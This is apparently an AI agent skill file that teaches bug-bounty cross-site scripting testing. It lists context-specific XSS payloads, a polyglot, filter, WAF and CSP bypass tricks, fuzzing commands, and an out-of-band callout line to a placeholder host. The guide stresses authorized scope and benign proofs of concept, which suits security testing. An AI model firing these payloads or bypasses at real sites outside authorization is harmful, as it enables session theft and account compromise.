---
name: bounty-xss
description: Bug-bounty XSS: finding injection points, context-aware payloads (HTML/attr/JS/URI), filter/WAF and CSP bypass, and safe non-destructive PoCs — in scope only.
---

# Bug-Bounty XSS

**When to use:** You suspect reflected, stored, or DOM-based XSS on an in-scope bounty asset and need to find the injection point, build a context-aware payload, get past filters/CSP, and prove impact with a safe PoC.

**Scope & authorization:** Test only assets inside the program's written scope. XSS PoCs must be **non-destructive and self-contained** — fire against your own test account/session. Use `alert(document.domain)` / `console.log` / a DNS-or-HTTP callout to a collaborator host you control. Never exfiltrate real users' cookies or data, never spray a stored payload where it executes in other real users' browsers, never pop alerts in a shared/admin context. If a payload would hit other users (stored XSS on a public field), stop at a benign marker and report — don't weaponize.

Cross-reference **bounty-injection** for server-side classes and **ctf-web** for broader web methodology.

---

## 1. Methodology checklist

1. **Find reflection/storage.** Inject a unique canary (e.g. `bx9z1q`) into every input: GET/POST params, path segments, headers (`Referer`, `User-Agent`, `X-Forwarded-For`), cookies, JSON fields, file names/metadata. Search responses (and other pages, for stored) for where it lands.
2. **Identify the context.** Where exactly does the canary appear? HTML body, tag attribute (quoted/unquoted), inside `<script>`, inside an event handler, URL/`href`/`src`, CSS, or a JS sink (DOM). Context dictates the payload.
3. **Probe what's allowed.** Inject context-breaking metacharacters (`< > " ' / = { } ( ) ;` backtick) and see which survive, which get encoded, which get stripped. This reveals the filter.
4. **Build the minimal payload** for that context (section 4).
5. **Bypass filters/WAF** if the clean payload is blocked (section 5).
6. **Account for CSP** — a reflected payload may land but not execute (section 6).
7. **Confirm execution** with a safe marker, capture the minimal PoC, note stored vs reflected and the exact URL/steps.
8. Report later (Stage 21) — here, just prove it.

---

## 2. Tools to reach for

- **Intercepting web proxy:** capture requests, then replay/mutate to inject canaries and payloads with real session state — the core loop for XSS. List captured requests, pick ones reflecting input, mutate the parameter, replay.
- **`ffuf`:** fuzz for reflected parameters and reflection points at scale:
  ```bash
  # find params whose value is reflected (grep for the canary in the response via -mr)
  ffuf -u 'https://TARGET/search?FUZZ=bx9z1q' -w burp-parameter-names.txt -mr 'bx9z1q'
  ```
- **`httpx`:** quickly check many hosts/paths and capture response bodies to grep for reflections and CSP headers.
- **`nuclei`:** run XSS/reflection templates for quick signal, then verify by hand:
  ```bash
  nuclei -u https://TARGET -tags xss,dom
  ```
- **A browser (DOM XSS):** for DOM sinks you must read the JS and test in a real DOM — `nuclei`/`ffuf` only catch reflections, not client-side flows.
- **DNS/HTTP callout host** (collaborator): for blind/stored XSS confirmation without touching user data.

---

## 3. Finding injection points

- **Reflected:** value from the request echoed into the immediate response (search, error messages, "you searched for X", hidden form fields prefilled from params).
- **Stored:** value saved then rendered later / to others — profile fields, comments, usernames, filenames, support tickets, log viewers, admin dashboards. Inject a canary, then browse everywhere it might render.
- **DOM-based:** no server round-trip needed; JS reads a **source** and writes a **sink**.
  - Sources: `location`, `location.hash`, `location.search`, `document.URL`, `document.referrer`, `window.name`, `postMessage`.
  - Sinks: `innerHTML`, `outerHTML`, `document.write`, `insertAdjacentHTML`, `eval`, `setTimeout`/`setInterval(string)`, `Function()`, `$(...).html()`, `el.src`/`href`, `location=`.
  - Read the app's JS, trace source→sink, then craft input in the fragment/query that reaches the sink.

Always test non-obvious inputs: HTTP headers reflected into pages, JSON APIs that feed a client renderer, SVG/filename reflection, markdown fields.

---

## 4. Context-aware payloads

First reflect the canary, see the exact surrounding bytes, then break out of *that* context with the least noise.

**HTML element body** (`<div>HERE</div>`): inject a tag.
```html
<svg onload=alert(document.domain)>
<img src=x onerror=alert(document.domain)>
```

**Quoted attribute** (`<input value="HERE">`): close the attribute (and tag) first.
```html
"><svg onload=alert(document.domain)>
```
If you can't break the tag, break only the attribute to add an event handler:
```html
" autofocus onfocus=alert(document.domain) x="
```

**Unquoted attribute** (`<input value=HERE>`): a space starts a new attribute.
```html
x onmouseover=alert(document.domain)
```

**Inside `<script>`** (`var q = "HERE";`): close the string/statement.
```javascript
";alert(document.domain)//
</script><svg onload=alert(document.domain)>
```

**Event-handler attribute** (`onclick="doX('HERE')"`): the value is already JS — break the string.
```javascript
');alert(document.domain)//
```

**URL / href / src context** (`<a href="HERE">`): use a JS URI.
```
javascript:alert(document.domain)
```
(Useful for `href`, `src`, `formaction`, open-redirect-to-XSS. Note many frameworks now block `javascript:`.)

**DOM sink via fragment** (e.g. app does `el.innerHTML = location.hash.slice(1)`):
```
https://TARGET/#<img src=x onerror=alert(document.domain)>
```
For `innerHTML`, inline scripts don't run — use `<img onerror>`/`<svg onload>`.

**Polyglot** (when you can't see the context, one string for several):
```
jaVasCript:/*-/*`/*\`/*'/*"/**/(/* */oNcliCk=alert(document.domain) )//%0D%0A%0d%0a//</stYle/</titLe/</teXtarEa/</scRipt/--!>\x3csVg/<sVg/oNloAd=alert(document.domain)//>\x3e
```

---

## 5. Filter / WAF bypass basics

- **Case & whitespace:** `<ScRiPt>`, `<svg/onload=...>`, tabs/newlines between attr and `=`.
- **Alternate tags/handlers:** if `<script>` is blocked, `<svg onload>`, `<img onerror>`, `<body onload>`, `<details open ontoggle>`, `<input autofocus onfocus>`, `<marquee onstart>`.
- **No parentheses:** `onerror=alert\`1\`` (template literal), or `throw onerror=alert,1337` patterns.
- **Encoding:** HTML entities in attribute/handler (`&#x61;lert`), URL-encoding (`%3c`), double-encoding, unicode escapes in JS context (`\u0061lert`).
- **Keyword filters:** split/obfuscate — `al\u0065rt`, `window['al'+'ert']`, `top['al'+'ert']`, `eval('ale'+'rt(document.domain)')`, `(alert)(document.domain)`.
- **Blocked quotes:** backticks for strings; `String.fromCharCode(...)`; `document.domain` without quotes.
- **Blocked `.` :** `document['cookie']`, `window['location']`.
- **Stripped-once filters:** `<scr<script>ipt>` → when the inner `<script>` is removed, the outer reassembles.
- **Mutation XSS (mXSS):** payloads that are safe as parsed but become dangerous after the browser/sanitizer re-serializes DOM (e.g. in `<noscript>`, `<template>`, or namespace-confused SVG/MathML). Try when a sanitizer (DOMPurify et al.) is in play — check its version for known mXSS bypasses.
- **WAF-specific:** rotate payload shape, use less-common events/tags, chunk with comments, and confirm which exact token triggers the block by bisecting in the proxy.

Narrow the filter empirically (probe metacharacters from step 3) rather than throwing a huge payload list.

---

## 6. CSP considerations

A reflection can land but not fire under a Content-Security-Policy. Check the `Content-Security-Policy` response header first.

- **Inline-script blocked** (no `'unsafe-inline'`): event handlers and `<script>alert()</script>` won't run. Look for:
  - **Whitelisted-origin bypass:** a `script-src` allowing a CDN/host where you can host or find a callback gadget (e.g. JSONP endpoints on an allowed domain, outdated AngularJS for template injection).
  - **`'unsafe-eval'` present:** client-side template/sandbox escapes become viable.
  - **Missing `base-uri`:** inject `<base href>` to hijack relative script loads.
  - **`'strict-dynamic'`:** find an allowed script that dynamically creates scripts from attacker-controlled input.
  - **Nonce reuse / predictable nonce / reflected nonce:** reuse it.
  - **`object-src`/`default-src` gaps:** plugin/`<object>` or other vectors.
- **DOM XSS under CSP:** if the sink executes via an already-trusted inline flow (e.g. a framework `eval`), CSP may not save it.
- If CSP genuinely blocks execution and no bypass exists, the XSS may be **non-exploitable** — note that honestly rather than overclaiming. A report should reflect real, demonstrated impact.

---

## 7. Confirming impact & minimal non-destructive PoC

**Confirm execution** with a benign, self-targeted marker. Prefer, in order:
1. `alert(document.domain)` — shows the code runs in the target's origin (the key point for severity). `document.domain` proves *which* origin.
2. `console.log('xss-<yourhandle>-'+document.domain)` — quieter, good for stored where an alert would annoy others; still self-scoped.
3. **Callout** to a collaborator you control for blind/stored: `new Image().src='//YOURHOST/x?d='+document.domain` — proves execution out-of-band **without** sending anybody's cookie or data. Put only the origin/a static marker in the callout, never `document.cookie` or user data.

**Minimal PoC rules:**
- One request / one URL / one payload that a triager can reproduce in their own session. Provide the exact reflected context and the single working payload.
- For reflected: a GET URL is ideal (`https://TARGET/search?q=<svg onload=alert(document.domain)>`). If POST, give the exact body and steps.
- For stored: inject into **your own** profile/record; show it executing when **you** view your own object. Do not place it on a field rendered to other real users or staff. If the only execution path is "an admin opens it," describe the vector and stop at a benign, self-contained marker — don't bait real staff.
- For DOM: give the fragment/query URL and name the source→sink.
- **Never** include a PoC that steals cookies/sessions/data from real users, defaces, keylogs, or performs state-changing actions on others' behalf. Proving `alert(document.domain)` fires in the origin is sufficient impact evidence.

Keep the artifact tiny and benign. Evidence capture and the full write-up come later (Stage 21) — here you just establish the bug cleanly and safely.
